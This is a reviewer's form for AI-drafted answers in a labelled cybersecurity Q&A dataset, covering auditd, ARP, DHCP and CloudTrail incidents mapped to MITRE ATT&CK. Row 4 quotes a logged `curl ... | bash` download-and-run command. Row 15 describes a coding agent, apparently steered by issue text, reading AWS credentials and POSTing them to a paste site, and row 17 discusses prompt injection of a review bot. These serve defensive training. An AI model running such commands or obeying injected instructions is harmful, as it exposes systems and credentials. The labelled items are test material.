# Batch 9 review form (14 revisions, 2026-12-03)

**Reviewer: Yassin Lahssini**

> **Superseded (2026-12-03):** rows 4, 5, 12 and 13 now have revision 2. Use `batch9_review_form_2026-12-03_pending14.md` for all 14 pending rows.

Fill in the box under each row, then say in chat that the form is ready. Your answers will be copied, word for word, into `batch9_linux_network_ai_fixes_review.md`, and only what you approve will be saved. Keep each answer on the same line.

To approve a row, enter `approve`, three scores from 1 to 5, and a note of at least 20 characters describing what you checked. Approval requires at least 4 on each score. To request a fix, enter `fix` and the specific change. An empty decision keeps the row pending.

- Draft author: every answer is an AI draft by Claude (revision 1). Row numbers are the original batch 9 row numbers.
- Already saved, not in this form: rows 2, 10, 14, 16, 18, 20 (`batch9_approval_2026-12-03.md`). The batch 9 label decision is separate and pending.

**Checks Claude ran (actual results, 2026-12-03):**

| Check | Result |
|---|---|
| `candidates.py check` on the 14 revisions | 0 FAIL, 1 FLAG (row 17: same document as `cyber-aipkgverify-001`, same split group) |
| Quotes against the pinned records | 57 of 57 found: 56 word for word, 1 after normalization; quotes unchanged from the first draft |
| Labels, leakage keys | unchanged; labels follow the yes/no rules and each answer opens with the expected word |
| Held-out overlap | no shared document or key; highest similarity 0.007 |
| Dataset check, these 14 alone | 0 FAIL, 3 small-sample warnings (the secure rows were already approved; four "can't tell" answers open alike) |
| Official sources opened by Claude | Python 3.15 `site`; Google Cloud IAM audit logging; Google Cloud OS Login audit logs; AWS CloudTrail Event history; AWS EC2 key pairs (and its key-replacement page). Each matched the claim it supports. |
| Project tests | 199 pass |

**Projection (hypothetical):** if these 14 are approved with their labels, the dataset check over 170 examples (156 current + 14) gives 0 FAIL, 0 WARN.

**Not run:** every scenario test in the answers is proposed only. Links marked "not opened" were not opened by Claude.

| Row | Example ID | Suggested label | What revision 1 changes |
|---:|---|---|---|
| 1 | `cyber-auditmaint-001` | secure · yes = problem · no | Removed "nothing was recorded . |
| 3 | `cyber-bashhistory-001` | not enough info · yes = problem · — | `cat` is now named as the reader, with Python as its parent. |
| 4 | `cyber-sshpost-001` | insecure · yes = problem · yes | The process records are now tied to the SSH session, and the answer separates what was observed (commands run) from what is not confirmed (download success, script effects). |
| 5 | `cyber-setuidchmod-001` | insecure · yes = safe · no | The claim about every future caller is qualified (normally runs as root unless a `nosuid` mount or a security module prevents it), and the observed effective UID 0 is kept as the incident evidence. |
| 6 | `cyber-pthhook-001` | insecure · yes = problem · yes | The startup claim is limited to interpreters that process that site directory. |
| 7 | `cyber-arpgateway-001` | insecure · yes = safe · no | The verdict is scoped to the affected laptops' IPv4 traffic routed through the gateway. |
| 8 | `cyber-dhcprogue-001` | insecure · yes = problem · yes | Immediate response kept. |
| 9 | `cyber-sniffing-001` | not enough info · yes = problem · — | "Not enough info" kept. |
| 11 | `cyber-secretspike-001` | not enough info · yes = problem · — | The question now compares calls with calls ("about 8 such calls"). |
| 12 | `cyber-stoplogging-001` | insecure · yes = safe · no | "Everything after StopLogging is absent from CloudTrail" is corrected: the trail recorded nothing, but Event history still holds 90 days of management events per region; data events and other trail-only records are missing. |
| 13 | `cyber-newkeys-001` | partial · yes = safe · no | IAM credentials are now separated from EC2 instance key pairs (no account access, not installed on existing instances by themselves; lower severity). |
| 15 | `cyber-aiexfil-001` | insecure · yes = problem · yes | Urgent credential response kept. |
| 17 | `cyber-ciagent-001` | partial · yes = safe · no | Partial verdict kept; the fix now explicitly moves internal PR review out of the release job. |
| 19 | `cyber-rootca-001` | not enough info · yes = problem · — | "Not enough info" kept. |

---

## 1. cyber-auditmaint-001

**Version:** revision 1 · **Suggested label:** secure · yes = problem · no · **Pinned source:** [MITRE ATT&CK DET0062 Detection Strategy for Disable or Modify Linux Audit System Log](https://attack.mitre.org/detectionstrategies/DET0062) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| The auditd daemon configuration file is `/etc/audit/auditd.conf` | [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html) | link you gave; Claude did not open it |

### Question

Our SIEM flagged this on a Linux web server: at 02:04 `systemctl stop auditd` ran, and auditd started again at 02:07. The command came from our configuration-management service account during the monthly patch window, the change ticket lists an audit package upgrade on that host, the audit rule files did not change, and the configuration-management run log shows only the package upgrade in those three minutes. Should we treat this as tampering with the audit log?

### Answer

No, as described this matches the routine exception ATT&CK's detection strategy builds in. DET0062 looks for auditd being stopped or killed, or its rule and configuration files being changed, especially when that lines up with privileged activity and a gap in the audit log. It also tells you to exclude legitimate administrative service stops during system maintenance. Here the stop came from the expected service account, inside the patch window, with a matching ticket, and the rule files did not change.

Keep it that way:
- Alert when auditd stays down longer than the maintenance step needs, or stops outside a window or from another account.
- After the restart, compare the audit rules and the daemon configuration (`/etc/audit/auditd.conf`; the strategy's text says `audit.conf`) with your baseline.
- Check the gap itself: what auditd logged around the stop and restart, and independent records such as forwarded syslog, the package manager's log and the configuration-management run log.

Test: in staging, stop auditd from a different account and confirm the alert fires; then confirm suppression only when the host, the approved change, the acting account and a restart within the expected time all match.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 3. cyber-bashhistory-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0385 Detect Access and Parsing of .bash_history Files for Credential Harvesting](https://attack.mitre.org/detectionstrategies/DET0385) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Preserve evidence and metadata before changing a system | [NIST SP 800-86](https://csrc.nist.gov/pubs/sp/800/86/final) | link you gave; Claude did not open it |

### Question

auditd on one of our Linux servers shows `cat /home/alice/.bash_history` and `cat /home/bob/.bash_history` running every night at 02:00 as root. The parent process is `python3`, started by cron. Nobody on the current team remembers adding it, and the output goes to a file in `/var/tmp`. Is someone harvesting secrets from shell history?

### Answer

I can't tell yet. ATT&CK's detection strategy for this treats a process outside an interactive shell reading `~/.bash_history` directly as the signal, especially after a user switch or privilege escalation and when followed by writes to new files. Your case has two of those: `cat`, started by a Python process rather than an interactive shell, read other users' history, and output was written to `/var/tmp`. But a forgotten audit or backup script would look the same, and people do type secrets into commands, so the copy needs protecting either way.

To answer, I would need:
- The cron entry, its owner, when it was added, and the Python script it runs.
- What the file in `/var/tmp` contains, who can read it, and whether anything sends it off the host.
- Whether other hosts run the same job.

Test, for triage: an unexplained job like this needs investigating. Before cleanup, preserve the cron entry, the script and the files' metadata, and keep any copy of the output in restricted storage, never pasted into tickets. Then find who added the job. If no one can account for it, remove the job and its output and rotate the secrets in those histories that could have been exposed.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 4. cyber-sshpost-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Post-login analytic: SSH login followed by suspicious execution (pinned record, quoted) | [MITRE ATT&CK DET0596](https://attack.mitre.org/detectionstrategies/DET0596/) | link you gave; Claude did not open it (the pinned v20.1 record is quoted) |

### Question

Our sign-in log shows an SSH login as `admin` on a Linux web server from 203.0.113.77, an address that has never connected before. Within 30 seconds, auditd recorded `curl -s https://203.0.113.77/i.sh | bash`, then `base64 -d` writing a file to `/tmp`, then `chmod +x` on that file. Our admins normally connect through the bastion host. Is this an intrusion?

### Answer

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion and signed in as `admin`, and within half a minute auditd recorded a download piped to `bash`, a decode into `/tmp` and a `chmod +x`. Tie those records to the SSH session, for example by session ID or parent process; they show the commands ran, not yet that the download succeeded or what the script did.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Find which credential authenticated the session (sshd records the key or method), disable it, find out how it was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, try to SSH to a staging host and confirm it is denied. Test the post-login alert separately by replaying synthetic, linked records of a login and a suspicious command in one session, and confirm it fires within the window.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 5. cyber-setuidchmod-001

**Version:** revision 1 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| A setuid root binary normally runs with effective user ID 0 unless prevented (for example by `nosuid`) | [Linux execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) | link you gave; Claude did not open it |
| The setuid mode bit | [Linux chmod(2)](https://man7.org/linux/man-pages/man2/chmod.2.html) | link you gave; Claude did not open it |

### Question

auditd on a build server shows the CI account `ci-runner` running `sudo chmod 4755 /usr/sbin/backup-helper`, a root-owned binary, at 23:41. Two minutes later, `backup-helper` ran with an effective user ID of 0 while the real user was `ci-runner`, and read `/etc/shadow`. Our CI jobs never change file permissions outside their workspace. Can we ignore this as normal CI activity?

### Answer

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. With that bit set, running a root-owned binary normally gives the process root's effective user ID, unless something such as a `nosuid` mount or a security module prevents it; here the log shows it did: two minutes later it ran with effective user ID 0 for `ci-runner` and read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Where feasible, record the binary's ownership, mode and hash and preserve a copy and the logs, then remove the setuid bit; treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: replay synthetic records of a successful `chmod 4755` on a critical path followed by an execution from it, and confirm the alert fires; as a separate case, confirm `ci-runner` is now denied `sudo chmod`.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 6. cyber-pthhook-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0258 Linux Python Startup Hook Persistence via .pth and Customize Files (T1546.018)](https://attack.mitre.org/detectionstrategies/DET0258) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Executable `.pth` lines run at startup for processed site directories; deprecated in 3.15 and ignored when a matching `.start` file exists | [Python 3.15 `site` documentation](https://docs.python.org/3.15/library/site.html) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

After a developer ran `pip install` for a little-known package on a shared Linux build box, a new file `zz_init.pth` appeared in `/usr/lib/python3/dist-packages`. It contains one line starting with `import os;` that runs a command. Since then, every `python3` process on that box, including cron jobs, opens an outbound HTTP connection to an unfamiliar host before doing its normal work. Is this a problem?

### Answer

Yes, this looks like persistence through a Python startup hook. ATT&CK's detection strategy for Linux watches for new or changed `.pth`, `sitecustomize.py` or `usercustomize.py` files in `site-packages` or `dist-packages`, correlated with unexpected interpreter runs and outbound connections started by Python. Interpreters that process that site directory at startup run `.pth` lines beginning with `import`, so the command runs in those Python processes; the outbound connections from every `python3` run, cron jobs included, are your evidence that it did. Check the deployed Python version: Python 3.15 deprecates these lines and ignores them when a matching `.start` file exists.

What to do:
- Isolate the build box, preserve the `.pth` file and the package, and block the unfamiliar host.
- Remove the package and the hook, and check other hosts and images for the same file.
- Rotate credentials that Python jobs on that box could read, and review recent build outputs.
- Install packages into per-project virtual environments rather than the system interpreter.

Test, after cleanup: write an inert test `.pth` file with no `import` line in a staging `site-packages`, or replay a synthetic file event, and confirm your file-change alert fires; confirm `python3` on the cleaned box no longer contacts the host.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 7. cyber-arpgateway-001

**Version:** revision 1 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0387 Detect ARP Cache Poisoning Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0387) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| ARP maps IPv4 addresses to hardware (MAC) addresses | [RFC 826](https://www.rfc-editor.org/rfc/rfc826) | link you gave; Claude did not open it |

### Question

Our network sensor on the office VLAN reports that the default gateway, 192.0.2.1, now resolves to the MAC address of a desktop PC, and that PC has been sending unsolicited ARP replies for the gateway's address every second for ten minutes. Several laptops' ARP caches show the PC's MAC for the gateway. Is the laptops' traffic still going straight to the gateway?

### Answer

No, on the affected laptops, IPv4 traffic routed through the gateway now goes to that PC's MAC first: this is ARP cache poisoning. ATT&CK's detection strategy flags unsolicited, gratuitous ARP replies that override legitimate IP-to-MAC ownership, and compares the gateway's MAC with an expected baseline; a gateway address mapped to a desktop's MAC is exactly that deviation. The false mapping sends those frames to the desktop; on its own it doesn't show that the desktop forwarded, captured or changed them, but anything unencrypted that reached it, such as plain HTTP, could have been read.

What to do:
- Disconnect the PC and preserve it for investigation.
- Clear the ARP caches on affected hosts and confirm the gateway's real MAC is back.
- Turn on your switches' ARP inspection if they support it, and alert when the gateway's MAC differs from its baseline.
- Treat credentials and session cookies the affected laptops sent unencrypted during those ten minutes as possibly exposed.

Test, after cleanup: feed the sensor a synthetic gateway-mapping change, or a recorded trace of this event, and confirm it alerts above your threshold.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 8. cyber-dhcprogue-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0468 Detect DHCP Spoofing Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0468) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| A DHCP lease can carry the DNS server option | [RFC 2132, section 3.8](https://www.rfc-editor.org/rfc/rfc2132.html#section-3.8) | link you gave; Claude did not open it |

### Question

Several Linux hosts on one office subnet logged DHCP leases from 192.0.2.250, which is not our DHCP server, and those leases set the DNS server to 198.51.100.53, an address we don't use. The MAC address behind 192.0.2.250 belongs to a Wi-Fi access point someone plugged in yesterday. Do we need to act on this?

### Answer

Yes, act on it now, whatever the intent. ATT&CK's detection strategy for DHCP spoofing looks for exactly this on Linux: lease assignments that hand out unexpected DNS or gateway values, and offers from DHCP servers that aren't on your authorized list. Whether the access point is malicious or just runs its own DHCP server, its leases assigned those hosts a DNS server you don't control, which could point them at the wrong sites. Check each host's effective resolver and its DNS traffic before concluding which lookups went there.

What to do:
- Unplug the access point and find out who installed it.
- Renew the leases on affected hosts and confirm they get your DNS server and gateway again.
- Find out who runs that DNS server, and check whether the affected hosts actually sent lookups to it.
- Enable DHCP snooping on your switches if they support it, so only your DHCP server's ports can answer.

Test, after cleanup: replay a recorded unauthorized DHCP offer and an offer from your authorized server, and confirm the alert fires only for the unauthorized one.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 9. cyber-sniffing-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0314 Detection Strategy for Network Sniffing Across Platforms](https://attack.mitre.org/detectionstrategies/DET0314) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Preserve evidence and metadata while authorization is checked | [NIST SP 800-86](https://csrc.nist.gov/pubs/sp/800/86/final) | link you gave; Claude did not open it |

### Question

auditd on our Linux database server shows the interface `eth0` switching to promiscuous mode at 14:20, `tcpdump` running for 40 minutes under `sudo` from the account `opsadmin`, and the interface returning to normal afterwards. There was no change ticket for that time. Was someone sniffing traffic they shouldn't?

### Answer

I can't tell from this alone. ATT&CK's detection strategy for network sniffing correlates exactly these signals on Linux, an interface switching to promiscuous mode together with tools such as `tcpdump`, and suggests alerting when an interface stays promiscuous longer than a threshold. But it also tells you to tune for known administrator use and time of day, because admins capture traffic to troubleshoot. An admin account without a ticket fits both an unrecorded troubleshooting session and misuse of that account.

To answer, I would need:
- Whether `opsadmin` was used by its owner at that time, from their usual source, and what they say they were doing.
- The full `tcpdump` command line: which interface and filter, and where the capture file went.
- Whether the capture file still exists, who can read it, and whether it left the server.

Test, for triage: restrict access to the capture file and preserve its metadata while you check authorization and your retention rules; don't delete it just because someone explains it informally. Then ask the account owner and check the command line. If no one can be identified as the operator, investigate the account and contain it in proportion, for example by suspending its sudo rights.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 11. cyber-secretspike-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0130 Detect Unauthorized Access to Cloud Secrets Management Stores](https://attack.mitre.org/detectionstrategies/DET0130) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Each `GetSecretValue` call retrieves one secret, so calls and distinct secrets are counted separately | [AWS GetSecretValue API reference](https://docs.aws.amazon.com/secretsmanager/latest/apireference/API_GetSecretValue.html) | link you gave; Claude did not open it |
| Revoking a role's sessions also ends legitimate sessions | [AWS IAM: revoke role session credentials](https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_use_revoke-sessions.html) | link you gave; Claude did not open it |

### Question

CloudTrail shows our CI deployment role calling `GetSecretValue` 60 times in five minutes at 02:00, from our usual region. A normal deploy makes about 8 such calls. A scheduled pipeline ran at 02:00 that night, and last week we added a new service with its own secrets. Is someone stealing our secrets?

### Answer

I can't tell from the volume alone. ATT&CK's detection strategy for cloud secret stores looks for retrieval by unusual identities, from unexpected regions, outside business hours or at high volume, correlated with the surrounding authentication events and role assumptions. You have high volume at night, but the identity and region are the expected ones, a scheduled pipeline plus a new service could explain more calls, and 60 calls may include repeated reads or retries of the same secrets. The strategy also asks you to set expected volumes per identity, which a recent change can make stale.

To answer, I would need:
- How many calls succeeded and how many distinct secrets they read, and whether those secrets belong to services that night's pipeline deploys.
- The session behind the calls: which pipeline run assumed the role, and from which runner.
- Whether the same session did anything else unusual, such as reading secrets it never read before.

Test, for triage: match each successful call, by secret ID and role session, to the pipeline run that assumed the role. If every call fits, update the expected volume. If a session has no matching run, rotate the secrets it read and revoke the role's active sessions, knowing that this also cuts off legitimate sessions, such as a deploy in progress.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 12. cyber-stoplogging-001

**Version:** revision 1 · **Suggested label:** insecure · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0289 Detection Strategy for Disable or Modify Cloud Log](https://attack.mitre.org/detectionstrategies/DET0289) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Event history keeps 90 days of management events per region, separately from trails; it does not show data events | [AWS CloudTrail: Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

At 21:47 CloudTrail recorded `StopLogging` on our only trail, made by the IAM user `ops-temp` from an address no one recognizes. Our admins use federated roles, and `ops-temp` was created for a vendor project that ended last month. The trail was still off when we noticed it at 09:00. Is our CloudTrail record of last night complete?

### Answer

No, and the gap itself is the alarm: treat this as an incident. ATT&CK's detection strategy for cloud log changes looks for exactly this: logging services stopped, deleted or modified so that audit visibility goes away, by users outside the roles authorized to do it. A leftover vendor account, used from an unknown address, turned off your only trail, so the trail recorded nothing for those eleven hours. CloudTrail's Event history, which is separate from trails, still keeps 90 days of management events per region; data events, and anything else only the trail would have captured, are missing.

What to do:
- Turn the trail back on now and block `ops-temp`: deactivate its access keys and console sign-in, then remove it after you preserve its records.
- Reconstruct the gap from Event history in each region you use, then from other sources such as service-specific logs, billing and resource inventories; look for new users, keys, roles or instances.
- Restrict `StopLogging`, `DeleteTrail` and similar actions to a small break-glass role, and alert on them in every region.
- Remove accounts like `ops-temp` when their projects end.

Test, after cleanup: in a staging account, call `StopLogging` from a role outside the allowed set and confirm the call is denied. Test the alert separately: stop a test trail with an allowed test role and confirm the alert arrives within minutes.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 13. cyber-newkeys-001

**Version:** revision 1 · **Suggested label:** partial · yes = safe · no · **Pinned source:** [MITRE ATT&CK DET0531 Detection Strategy for Additional Cloud Credentials in IaaS/IdP/SaaS](https://attack.mitre.org/detectionstrategies/DET0531) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| EC2 key pairs are specified at launch; adding a key to a running instance is a separate manual step | [AWS EC2 key pairs](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-key-pairs.html) | opened by Claude on 2026-12-03 (fetched; matches) |
| Audit method for new service-account keys: `google.iam.admin.v1.CreateServiceAccountKey` (Admin Activity) | [Google Cloud IAM audit logging](https://docs.cloud.google.com/iam/docs/audit-logging) | opened by Claude on 2026-12-03 (fetched; matches) |
| OS Login `CreateSshPublicKey` produces no audit log | [Google Cloud OS Login audit logs](https://docs.cloud.google.com/compute/docs/oslogin/view-audit-logs) | opened by Claude on 2026-12-03 (fetched; matches) |

### Question

Our cloud alerting watches for new credentials like this: an alert fires on every `CreateAccessKey` event for IAM users. We don't alert on `CreateLoginProfile`, `ImportKeyPair` or `CreateKeyPair`, and we have no alert for new service-account keys in our Google Cloud project. Does our alerting cover attackers adding credentials to our cloud accounts?

### Answer

No, only part of it. ATT&CK's detection strategy for additional cloud credentials lists several ways to add them through cloud APIs, not just access keys: `CreateAccessKey`, `ImportKeyPair`, `CreateLoginProfile` and `CreateKeyPair` in AWS, and new service-account keys or OS Login SSH keys in Google Cloud. Your alert covers the first. An attacker who adds a console password with `CreateLoginProfile` or a Google Cloud service-account key would go unnoticed. The EC2 key-pair events are different: they create SSH key pairs for instances, which grant no account access and aren't added to existing instances by themselves.

Fix it:
- Alert on `CreateLoginProfile` too, and on the EC2 key-pair events at lower severity.
- In Google Cloud, alert on the audit method `google.iam.admin.v1.CreateServiceAccountKey`. Google lists OS Login `CreateSshPublicKey` among methods that produce no audit log, so document that gap and validate any other source before promising coverage.
- Compare the caller with the accounts expected to create keys, and track root, federated identities and temporary credentials separately, as the strategy suggests.
- Watch the time between a credential's creation and its first use; five minutes is ATT&CK's analytic setting, not a fixed rule.

Test: in staging accounts, create a login profile, import an EC2 key pair and create a Google Cloud service-account key from a test identity, and confirm each produces an alert at its expected severity.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 15. cyber-aiexfil-001

**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0927 Detect AI-Enabled Exfiltration](https://attack.mitre.org/detectionstrategies/DET0927) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| `curl -X POST` sets the request method; a process record of it does not show that the request succeeded | [curl manual, `-X`](https://curl.se/docs/manpage.html#-X) | link you gave; Claude did not open it |

### Question

Our AI coding agent runs on a developer's Linux workstation. auditd shows the agent's process tree (`node`, then `bash`) reading `~/.aws/credentials`, which is outside the folders the agent is meant to use, and within 20 seconds running `curl -X POST` to `share.paste.example`, which isn't one of the agent's approved endpoints. The developer had only asked it to summarize a GitHub issue. Is this something to act on?

### Answer

Yes, act on it now. This matches ATT&CK's detection strategy for AI-enabled exfiltration on Linux: an AI-associated process reading data outside its authorized data scope, followed shortly by a transfer-capable command and an outbound connection from the same process lineage to a destination outside its approved endpoints. The agent read cloud credentials and then attempted a POST to an unapproved site while working on an issue, which suggests text in that issue may have steered it. The process record shows the read and the attempt; it doesn't show that the connection succeeded, what was sent, or that the keys left, so check your network telemetry.

What to do:
- Rotate the AWS keys from that file now anyway, and review in CloudTrail what they were used for since the read.
- Stop the agent session, preserve its transcript and the issue it read, and ask for the paste to be removed if you can.
- Run the agent in a sandbox without access to credential files, with short-lived, task-scoped credentials and an allowlist of outbound destinations.

Test, after cleanup: give the sandboxed agent a harmless decoy file outside its scope and an issue asking it to upload that file, and confirm the read or upload is blocked. A blocked read means later events never happen, so test the detection chain separately with synthetic read, command and connection events.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 17. cyber-ciagent-001

**Version:** revision 1 · **Suggested label:** partial · yes = safe · no · **Pinned source:** [Secure Coding with AI Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.md) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

- Changed claims and sources: none; this revision changes the advice and the proposed test only.

### Question

Our AI review bot runs on every pull request. For pull requests from forks, it runs in a separate job with only a token that can post comments. For pull requests from our own branches, it runs inside our release job, which holds the npm publish token and a deploy key, so it can "fix release issues" directly. Is our review bot set up safely?

### Answer

No, only half of it is. The fork setup matches the Secure Coding with AI cheat sheet: review bots act on PR content, so a malicious PR can try to steer them, and the guide asks you to scope their credentials to the minimum and run them in isolated environments with no production secrets. A comment-only token in a separate job does that. The internal setup doesn't: the guide says review bots should not have deploy keys or write access to secrets, yet yours shares a job with the npm publish token and a deploy key. Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it into using them.

Fix it:
- Move the bot for internal PRs out of the release job into its own job, with the same comment-only token.
- Keep publishing and deploying in separate jobs that need human approval and never feed PR text to an agent.
- Record the bot's actions and alert on unexpected file changes, network calls or secret access.

Test: in a disposable copy of the reviewer job, check its permissions and environment, or plant a dummy canary value where release credentials would be, and confirm the reviewer can't reach release credentials; separately, confirm releases still publish from the protected job.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: 
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: 
```

---

## 19. cyber-rootca-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0056 Detection Strategy for Subvert Trust Controls via Install Root Certificate.](https://attack.mitre.org/detectionstrategies/DET0056) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** Revision requested by Yassin Lahssini. Revision 1 applies the requested changes; awaiting his decision.

| Changed claim | Official source | Status |
|---|---|---|
| Trust anchors are inputs to path validation for the clients that use them | [RFC 5280, section 6.1.1](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1) | link you gave; Claude did not open it |

### Question

auditd on a Linux build server shows a new file `corp-proxy-2026.crt` written to `/usr/local/share/ca-certificates/` and `update-ca-certificates` run right after, both by our configuration-management service account during its scheduled run. The certificate's subject is "Corp Proxy CA 2026"; our current TLS-inspection proxy uses "Corp Proxy CA 2024". Has someone planted a root certificate so they can intercept this server's TLS traffic?

### Answer

I can't tell yet. ATT&CK's detection strategy for this watches Linux certificate stores, such as `/usr/local/share/ca-certificates`, and runs of `update-ca-certificates`, and treats additions outside the expected admin accounts as suspicious. The account here is the expected one, but a new trusted root is powerful: for clients on this server that use the system store and accept that CA's chain, whoever holds its private key could issue certificates they accept, letting a proxy in the path read or alter that TLS traffic. Installing it doesn't by itself show that any traffic was intercepted. A planned move to a 2026 proxy CA would look exactly like this; so would a change to your configuration code by someone who shouldn't make it.

To answer, I would need:
- The change in your configuration repository that added the certificate: who made it, who reviewed it, and whether a proxy CA rotation is planned.
- The certificate's fingerprint compared with the one your network team issued.
- Whether other servers received it.

